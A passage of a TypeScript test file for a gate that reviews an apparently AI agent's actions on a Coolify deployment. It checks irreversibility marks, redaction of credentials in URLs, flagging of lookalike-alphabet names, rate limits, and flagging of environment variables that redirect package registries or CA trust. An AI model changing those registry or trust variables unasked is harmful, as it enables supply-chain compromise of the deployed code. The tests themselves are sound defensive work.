    expect((await h.ask({ action: "storage", kind: "application", uuid: "app1", ...change })).status).toBe(400);
  }
});

test("settings that change the code or the reach are marked and come first", async () => {
  const h = harness();
  const fields = { is_gzip_enabled: true, git_repository: "acme/x", git_branch: "x", docker_registry_image_name: "x", docker_registry_image_tag: "x", base_directory: "/x", dockerfile_location: "/x", docker_compose_location: "/x",
    health_check_path: "/x", health_check_enabled: true, health_check_method: "GET", domains: "https://x.example.com", connect_to_docker_network: true };
  const shown = h.shown((await h.ask({ action: "update", kind: "application", uuid: "app1", fields })).json).slice(1);
  expect(shown.slice(0, -1).filter((l) => !l.startsWith("Changes which code runs or who can reach it: "))).toEqual([]);
  expect(shown.at(-1)).toBe("Set is_gzip_enabled to on.");
});

test("letters that only look Latin are pointed out, accents are not", () => {
  const careful = " (careful: it has letters of another alphabet that look like Latin ones)";
  for (const bad of ["p\u0430ypal", "https://\u0430\u0440\u0440.example.com", "sh\u03bfp", "\uff53hop", "sh\u0131p"]) expect(quoted(bad)).toBe(`"${bad}"${careful}`);
  for (const good of ["Příliš žluťoučký kůň úpěl ďábelské ódy", "Příliš".normalize("NFD"), "straße łódź", "https://shop.example.com/a-1", "日本"]) expect(quoted(good)).toBe(`"${good}"`);
});

test("the reason is quoted like other text of the agent, without room to imitate a line", async () => {
  const h = harness(), why = async (w: string) => JSON.parse((await h.ask({ action: "stop", kind: "application", uuid: "app1", why: w })).json.params).why;
  expect(await why(`  Fix.${" ".repeat(80)}\u00a0Requested by "devd"  `)).toBe('"Fix. Requested by \\"devd\\""');
});

test("credentials hidden in addresses", () => {
  const key = "aB3dE".repeat(5);
  for (const [raw, safe] of [["user:t0ken@git.example.com/acme/x", "git.example.com/acme/x"], [`https://hooks.example.com/services/T1/${key}`, "https://hooks.example.com/services/T1/…"], [`hooks.example.com/${key}/x`, "hooks.example.com/…/x"],
    ["ghp_abcdefghijklmnop@git.example.com/x", "…@git.example.com/x"], ["git@git.example.com:acme/x", "git@git.example.com:acme/x"], ["registry.example.com:5000/app@sha256:abc", "registry.example.com:5000/app@sha256:abc"],
    ["https://git.example.com/acme/customer-portal-frontend-2024", "https://git.example.com/acme/customer-portal-frontend-2024"]] as const) expect(safeText(raw)).toBe(safe);
});

test("only what destroys something is marked irreversible", async () => {
  const h = harness();
  const mark = async (body: object) => JSON.parse((await h.ask({ kind: "application", uuid: "app1", ...body })).json.params).irreversible;
  expect(await mark({ action: "delete" })).toBe("1");
  expect(await mark({ action: "delete", kind: "project", uuid: "prj1" })).toBe("1");
  expect(await mark({ action: "storage", change: "remove", storage_uuid: "vol1" })).toBe("1");
  expect(await mark(env([], [{ key: "OLD" }]))).toBe("1");
  for (const body of [env([{ key: "A", value: "1" }]), { action: "stop" }, { action: "storage", change: "update", storage_uuid: "vol1", fields: { name: "x" } }]) expect(await mark(body)).toBeUndefined();
});

test("one project cannot flood Coolify with reads", async () => {
  const h = harness(), read = (call: Call) => call("GET", "/api/coolify/acme/resources/server");
  for (let i = 0; i < 300; i++) if ((await read(h.alpha)).status !== 200) throw new Error(`refused after ${i}`);
  expect((await read(h.alpha)).status).toBe(429);
  expect((await read(h.delta)).status).toBe(200);
  expect((await h.alpha("GET", "/api/operations/1")).status).toBe(404); // following a request still works
});

test("overwriting a value or a file's content is irreversible, and the owner reads that the old one is lost", async () => {
  const h = harness();
  const ask = async (body: object) => { const r = await h.ask({ kind: "application", uuid: "app1", ...body }); return { mark: JSON.parse(r.json.params).irreversible, lines: h.shown(r.json).slice(1) }; };
  const changed = await ask(env([{ key: "API_KEY", value: "x" }]));
  expect(changed).toEqual({ mark: "1", lines: ["Change API_KEY. The value is not shown and devd did not check it. Its old value is lost.", "The change takes effect with the next deployment or restart."] });
  // The agent sees this too: the same value must not look different, or it could guess a secret.
  expect(await ask(env([{ key: "API_KEY", value: `${S}-api` }]))).toEqual(changed);
  expect((await ask(env([{ key: "API_KEY", value: `${S}-api`, is_shown_once: true }]))).mark).toBe("1");
  h.coolify.state.envs = [...h.coolify.state.envs, { uuid: "env3", key: "NODE_OPTIONS", value: "--old" }];
  const shown = await ask(env([{ key: "NODE_OPTIONS", value: "--new" }]));
  expect([shown.mark, shown.lines.includes("Change NODE_OPTIONS. Its old value is lost.")]).toEqual(["1", true]);
  const file = await ask({ action: "storage", change: "update", storage_uuid: "file1", fields: { content: "new" } });
  expect([file.mark, file.lines[1]]).toEqual(["1", "The current content is lost."]);
  expect((await ask({ action: "storage", change: "update", storage_uuid: "file1", fields: { mount_path: "/etc/b.conf" } })).mark).toBeUndefined();
});

test("variables that say where code comes from are marked and come first, without their value", async () => {
  const h = harness(), keys = ["npm_config_registry", "NPM_CONFIG_REGISTRY", "PIP_INDEX_URL", "PIP_EXTRA_INDEX_URL", "UV_INDEX_URL", "UV_DEFAULT_INDEX", "YARN_RC_FILENAME", "YARN_REGISTRY", "NODE_EXTRA_CA_CERTS"];
  const r = await h.ask(env([{ key: "PLAIN", value: "x" }, ...keys.map((key) => ({ key, value: `https://u:${S}@packages.example.com` }))]));
  expect(h.shown(r.json).slice(1, -1)).toEqual([...keys.map((k) => `Changes where code is downloaded from or whom it trusts: Add ${k}. The value is not shown and devd did not check it.`), "Add PLAIN. The value is not shown and devd did not check it."]);
  expect(r.text).not.toContain(S);
});

test("a name is shown as it is, marked when it looks like a login, and a delete has the uuid beside it", async () => {
  const h = harness(), name = "shop:old@billing", login = " (careful: this name looks like it contains a login or a token)";
  h.coolify.state.app.name = name;
  const r = await h.ask({ action: "delete", kind: "application", uuid: "app1" });
  expect(h.shown(r.json)[1]).toBe(`Delete the application "${name}"${login} (uuid app1). This cannot be undone.`);
  expect(JSON.parse(r.json.params).app).toBe(`Delete application "${name}"${login}`);
  h.coolify.state.app.name = "shop-web";
  expect(h.shown((await h.ask({ action: "delete", kind: "application", uuid: "app1" })).json)[1]).toBe('Delete the application "shop-web" (uuid app1). This cannot be undone.');
  expect(h.shown((await h.ask({ action: "storage", change: "remove", kind: "application", uuid: "app1", storage_uuid: "vol1" })).json)[1]).toBe('Remove the volume "shop-uploads" mounted at "/data" (uuid vol1).');
});
